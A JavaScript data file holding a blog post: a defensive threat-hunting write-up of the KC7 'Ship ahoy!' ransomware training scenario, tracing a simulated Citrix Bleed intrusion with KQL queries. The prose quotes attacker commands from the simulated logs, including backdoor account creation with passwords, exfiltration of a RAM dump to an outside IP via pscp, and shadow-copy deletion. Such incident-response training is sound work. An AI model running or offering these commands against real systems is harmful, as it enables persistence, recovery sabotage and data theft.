/**
 * Post: Ship Ahoy: Tracing a Ransomware Outbreak Back to a Citrix Bleed Access Broker
 */
window.PL1_POSTS.push({
  slug: "fokke-bv-unusual-ransomware-writeup",
  title: "Tracing a Ransomware Outbreak Back to a Citrix Bleed Access Broker",
  subtitle: "Why a ransomware investigation does not end at the Domain Controller: working backward from 83,000 encrypted files through an IAB handoff, noisy red herrings, and MFA-bypassing Citrix Bleed.",
  date: "2025-11-22",
  readTime: "16 min read",
  category: ["THREAT HUNTING", "WRITE-UP"],
  mitre: ["T1190", "T1003", "T1543.003", "T1053.005", "T1486", "T1490"],
  summary: "Working backward from a 166-host .Z0mbyt3 ransomware wave to uncover how a separate Citrix Bleed access broker broke in a month earlier, dumped RAM with MRCv120.exe, and handed off the foothold.",
  sections: [
    {
      id: "scoping-the-detonation",
      heading: "01. Scoping the Detonation (and Cutting Through 166 Hosts of Noise)",
      blocks: [
        {
          type: "p",
          text: "In KC7's **Ship ahoy! An Unusual Ransomware Investigation** (`FokkeBV` database, defending Dutch maritime shipper `fokke.nl`), you start the way most real ransomware calls start: someone drops a screenshot of a ransom note on a desktop (`z0mbiz_ate_uR_f!lez.txt`) and asks how bad it is."
        },
        {
          type: "p",
          text: "The first trap in a multi-host ransomware dataset is drowning in normal Windows chatter. Across 166 infected endpoints, `FileCreationEvents` is packed with `wuauclt.exe`, `OneDrive.exe`, `Chrome`, and `Dropbox`, while `ProcessEvents` is flooded with thousands of `RuntimeBroker.exe`, `Explorer.EXE`, `sihost.exe`, and `vmtoolsd.exe` rows. Instead of reading raw timelines, we anchor on the ransom note first to isolate our exact victim host list and impact window (`2025-10-27T09:17:44Z` on `XRGA-LAPTOP` through `2025-10-28T10:53:19Z`)."
        },
        {
          type: "code",
          language: "kql",
          title: "01_scope_ransomware_and_strip_noise.kql",
          code: `// 1. Scope affected hosts, SHA256, and first/last note creation
FileCreationEvents
| where filename == "z0mbiz_ate_uR_f!lez.txt"
| summarize FirstSeen=min(timestamp), LastSeen=max(timestamp), Hosts=dcount(hostname) by sha256

// 2. Find the encrypted file extension without wading through OneDrive/browser noise
let hosts = FileCreationEvents | where filename == "z0mbiz_ate_uR_f!lez.txt" | distinct hostname;
FileCreationEvents
| where hostname in (hosts) and timestamp between (datetime(2025-10-27T09:15:00Z) .. datetime(2025-10-28T12:00:00Z))
| where filename != "z0mbiz_ate_uR_f!lez.txt"
| summarize Count=count(), SampleFiles=make_set(filename, 5) by process_name
| order by Count desc

// 3. Isolate the batch payload commands by filtering for exact fleet-wide repetition (166x)
ProcessEvents
| where hostname in (hosts)
| summarize Count=count(), FirstSeen=min(timestamp), Parents=make_set(parent_process_name) by process_commandline
| where Count == 166
| order by FirstSeen asc`
        },
        {
          type: "p",
          text: "Look at why that third query works so well: normal background noise (`RuntimeBroker.exe`, `conhost.exe`) happens hundreds or thousands of times across irregular host counts, whereas a scripted ransomware batch file runs the **exact same command list once per victim**. Filtering `Count == 166` instantly strips out all Windows chatter and leaves **20** commands spawned by **`z0mbytes.bat`** (`27d90611f005db3a25a4211cf8f69fb46097c6c374905d7207b30e87d296e1b3`): 9 recovery-inhibition commands (`vssadmin`, `wmic shadowcopy`, `wbadmin`, and typoed `bcedit`) plus 11 trace-cleanup commands (typoed `wevutil cl ...`, registry `TypedPaths`/`RunMRU` wipes, and `icalcs.exe` locking down `C:\\Windows\\Temp\\syslog.txt`), running from `2025-10-27T09:14:21Z` until `2025-10-28T10:59:26Z`. Meanwhile, `cmd.exe` encrypted **83,000** files (`500` per host) with the `.Z0mbyt3` extension."
        }
      ]
    },
    {
      id: "tracing-batch-to-dc-and-ewsi",
      heading: "02. Tracing z0mbytes.bat Back to the Domain Controllers and Pivot Host",
      blocks: [
        {
          type: "p",
          text: "Knowing `z0mbytes.bat` hit 166 endpoints almost simultaneously raises an obvious operational question: *where was it staged, and how did it roll out?* Querying `FileCreationEvents` for `z0mbytes.bat` points straight to **`DC_offices`** under account `IT_god_mode`. Reading `DC_offices` chronologically explains the entire deployment."
        },
        {
          type: "p",
          text: "On `2025-10-26`, `IT_god_mode` arrived via `PSEXESVC.exe`, created a local/domain backdoor user (`net user cordyceps !nf3cTed /add`), and set Winlogon `DefaultUserName = cordyceps` with `AutoLogonCount = 1`. The next morning (`2025-10-27T09:12:48Z`), it pulled **`z0mbytes.bat`** from **`traintofokke.boo/n0mnom/z0mbytes.bat`**, added a `Run` key, and ran **`gpupdate /force`** at `09:14:17Z`. Three seconds later, the first endpoint executed `z0mbytes.bat`."
        },
        {
          type: "code",
          language: "kql",
          title: "02_trace_dc_deployment_and_infra.kql",
          code: `// 1. Inspect the full operator sequence on DC_offices
ProcessEvents
| where hostname == "DC_offices" and username == "IT_god_mode"
| project timestamp, parent_process_name, process_name, process_commandline
| order by timestamp asc

// 2. Pivot from traintofokke.boo A-records to sibling domains and external logins
let ips = PassiveDns | where domain == "traintofokke.boo" and qtype == "A" | distinct rdata;
PassiveDns | where rdata in (ips) and qtype == "A" | summarize Domains=make_set(domain), IPs=make_set(rdata);
AuthenticationEvents | where src_ip in (ips)`
        },
        {
          type: "p",
          text: "Pivoting `traintofokke.boo` in `PassiveDns` (filtering `qtype == \"A\"` so `NS`, `MX`, and `DMARC` TXT records don't clutter the result) returns four IPs (`206.188.196.20`, `162.33.177.56`, `103.199.16.92`, `51.81.42.234`) shared with two sibling domains: `allyourportarebelongto.us` and `yummybrains.food`. Checking `AuthenticationEvents` against those four IPs yields **1** hit: Logistics Manager **Anne Bonny** (`anbonny`) logging into **`EWSI-LAPTOP`** from `162.33.177.56` on `2025-10-25T07:56:03Z` with a distinctive Linux `Firefox/3.8` User-Agent."
        },
        {
          type: "p",
          text: "Following that `Firefox/3.8` User-Agent and inspecting `EWSI-LAPTOP` fills in the ransomware operator's full prep. On `2025-10-25`, right after searching `fokke.nl` from `51.81.42.234` (`yearly profit of the company`, `no more shipping`), they enumerated `Get-PSSessionConfiguration` (`remoteps.csv`) and `Get-ADDomainController` (`DClist.csv`), archived both with 7-Zip password **`br@!nz`**, uploaded them to `https://103.199.16.92:8443`, and created a reverse-SSH **scheduled task** (`GoogleUpdateTaskMachine` using `C:\\Windows\\temp\\syslog.txt` as the SSH private key, which explains why `z0mbytes.bat` later locked down `syslog.txt` with `icalcs.exe`!). The next day (`2025-10-26`), they used **`PSExec.exe`** with `IT_god_mode` to jump from `EWSI-LAPTOP` to `DC_offices` and **`DC_warehouses`**. (Note: `EWSI-LAPTOP` also has a noisy `DumpIt.exe` entry in `Desktop\\Response\\` that acts as classic background IR noise rather than part of the attack.)"
        }
      ]
    },
    {
      id: "missing-initial-access",
      heading: "03. The Missing Initial Access (Dead Ends and the Month-Old Login)",
      blocks: [
        {
          type: "p",
          text: "At this point you might think the case is wrapped up: attacker logs into `EWSI-LAPTOP`, moves to the DCs with `PSExec.exe`, pushes `z0mbytes.bat`. Except there is one huge gap: **how did they get `anbonny`'s credentials on `2025-10-25`, especially when `Employees` shows `mfa_enabled == True` for Anne Bonny?**"
        },
        {
          type: "p",
          text: "This is where two false leads trip up rushed hunts. First, checking `Email` (`8,708` rows) shows zero phishing emails carrying malicious links or attachments to `anbonny`. Second, checking `SecurityAlerts` (`120` rows) only shows unrelated generic background alerts. When phishing and alerts turn up dry, look directly at the victim's **authentication history** outside the corporate `10.x` subnet."
        },
        {
          type: "code",
          language: "kql",
          title: "03_find_hidden_earlier_compromise.kql",
          code: `// 1. Check all non-internal logins for anbonny to separate normal vs. anomalous behavior
AuthenticationEvents
| where username has "anbonny" and not(src_ip startswith "10.")
| project timestamp, hostname, src_ip, user_agent, result
| order by timestamp asc

// 2. Pivot on the September Mac PPC User-Agent using 'has' (tolerates malformed CSV rows)
AuthenticationEvents
| where user_agent has "PPC Mac OS X 10_7_2"
| project timestamp, hostname, src_ip, username, result
| order by timestamp asc`
        },
        {
          type: "p",
          text: "That first query reveals a surprise. Anne Bonny's normal home IP uses an IE8 Windows User-Agent, the ransomware crew logged in on `2025-10-25`, **and nearly a month earlier on `2025-09-27T04:46:02Z`**, someone else logged into `EWSI-LAPTOP` from `195.123.240.2` using a completely different User-Agent (`Mozilla/5.0 (Macintosh; U; PPC Mac OS X 10_7_2) ... Chrome/22.0.840.0`). Pivoting on that User-Agent (and using `has` instead of `==` because one `piheijn` row in the logs has a real-world CSV column-shift glitch!) uncovers three compromised managers from September: **`dajones`** (IT Manager **Davy Jones**, `HT1Z-DESKTOP`) on **`2025-09-24T06:02:58Z`**, `piheijn` (`GNGG-LAPTOP`) on `2025-09-26`, and `anbonny` on `2025-09-27`. Resolving those IPs in `PassiveDns` maps to a completely separate infrastructure: **`hullcrusher.net`** and **`harpooned.now`**."
        }
      ]
    },
    {
      id: "citrix-bleed-iab",
      heading: "04. Uncovering the Access Broker: Citrix Bleed, RAM Dumps & Service Masquerading",
      blocks: [
        {
          type: "p",
          text: "Davy Jones (`dajones`) also had MFA enabled, so how did a Mac PPC User-Agent log straight into `HT1Z-DESKTOP` on `2025-09-24T06:02:58Z`? Whenever an attacker bypasses MFA on a gateway, check **`InboundNetworkEvents`** and **`DeviceInfo`**. `DeviceInfo` shows `Citrix_Gateway` at `10.10.16.1`, and `InboundNetworkEvents` for that Mac PPC User-Agent tells the rest of the story in black and white."
        },
        {
          type: "code",
          language: "kql",
          title: "04_citrix_bleed_and_iab_post_exploit.kql",
          code: `// 1. Reconstruct edge recon and Citrix Bleed exploitation in InboundNetworkEvents
InboundNetworkEvents
| where user_agent has "PPC Mac OS X 10_7_2"
| project timestamp, src_ip, method, url, status_code
| order by timestamp asc

// 2. Follow Davy Jones' workstation post-exploitation (AD dump, orka user, MRCv120, WmiPrvSV)
ProcessEvents
| where hostname == "HT1Z-DESKTOP" and timestamp between (datetime(2025-09-24T06:00:00Z) .. datetime(2025-09-25T12:30:00Z))
| project timestamp, username, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "On `2025-09-24` at `04:05Z`, `39.106.141.68` searched `fokke.nl` for `login portal` and `netscaler access`. At `05:52Z`, the attacker fired 15 `GET` requests at `https://portal.fokke.nl/p/u/doAuthentication.do` (`200`), probed `/vpn/index.html` four times (`401`), and then hit `200 OK` on `/vpn/index.html` at `06:02:49Z` from `209.141.43.37`, just **9 seconds** before authenticating as `dajones` without MFA. That session-cookie hijack signature on a NetScaler gateway is textbook **Citrix Bleed (`CVE-2023-4966`)**."
        },
        {
          type: "p",
          text: "Once inside `HT1Z-DESKTOP`, this Initial Access Broker (IAB) behaved very differently from the ransomware crew that showed up a month later. First, they dumped AD group info into **`adrecon.txt`** and created a persistent local admin **`orka`** (`net user orka Lev14Th4n /add`, which someone later deleted via `net user orka /delete` on `2025-10-28T08:14:35Z`). On `2025-09-25`, they connected via SFTP on port **`5555`** (`sftp -P 5555 orka@195.123.240.2`), downloaded **Magnet RAM Capture (`MRCv120.exe`)** to dump memory (`dumped.r`), 7-Zipped it (`bagged.7z`), and exfiltrated it over port 53 (`pscp.exe -P 53 bagged.7z root@75.127.0.235:/root`). Finally, across `HT1Z-DESKTOP`, `GNGG-LAPTOP`, and `EWSI-LAPTOP`, they downloaded `sirensong.exe`, renamed it to **`WmiPrvSV.exe`** in `C:\\Program Files\\Common Files\\Services\\` (masquerading as legitimate `WmiPrvSE.exe`), and registered it as an auto-start Windows service."
        },
        {
          type: "callout",
          variant: "note",
          label: "WATCH OUT FOR BENIGN ENCODED POWERSHELL",
          text: "If you hunt `GNGG-LAPTOP` (`piheijn`) broadly, you will spot a Base64-encoded PowerShell command on `2025-09-25T11:22:21Z`. Always decode before attributing: it turns out to be a completely benign SCCM software-update command (`CCM_SoftwareUpdatesManager`), unrelated to either attacker."
        }
      ]
    },
    {
      id: "timeline-and-lessons",
      heading: "05. Two-Actor Timeline & Defensive Lessons",
      blocks: [
        {
          type: "table",
          headers: ["Actor", "Window (UTC)", "Infra / User-Agent", "Key Actions"],
          rows: [
            ["Actor 1: IAB (Orka)", "2025-09-24 to 09-27", "`hullcrusher.net`, `harpooned.now` / PPC Mac Chrome/22", "Exploited **Citrix Bleed** on `Citrix_Gateway`, hijacked `dajones` (`HT1Z-DESKTOP`), saved `adrecon.txt`, added `orka` (`Lev14Th4n`), SFTP port `5555`, dumped RAM with `MRCv120.exe`, deployed `sirensong.exe` as `WmiPrvSV.exe` onto `GNGG-LAPTOP` & `EWSI-LAPTOP`"],
            ["Actor 2: Ransomware (`z0mbytes`)", "2025-10-25 to 10-28", "`traintofokke.boo`, `allyourportarebelongto.us`, `yummybrains.food` / Linux Firefox/3.8", "Entered `EWSI-LAPTOP` (`anbonny`), stole `remoteps.csv` & `DClist.csv` (`br@!nz`), added `GoogleUpdateTaskMachine` task, moved via `PSExec.exe` (`IT_god_mode`) to `DC_offices` & `DC_warehouses`, created `cordyceps`, pushed `z0mbytes.bat` via `gpupdate /force` across 166 hosts (`.Z0mbyt3`)"]
          ]
        },
        {
          type: "callout",
          variant: "tip",
          label: "LESSONS FOR DEFENDERS",
          text: "First, patching Citrix Bleed without revoking active NetScaler sessions leaves hijacked cookies alive, and MFA does not protect an already-minted session token. Second, never treat a Domain Controller compromise as the root cause of a ransomware incident; always trace backward until you find the initial access vector, or you will miss the dormant IAB backdoors (`WmiPrvSV.exe`, `orka`) still sitting on executive laptops."
        }
      ]
    }
  ]
});
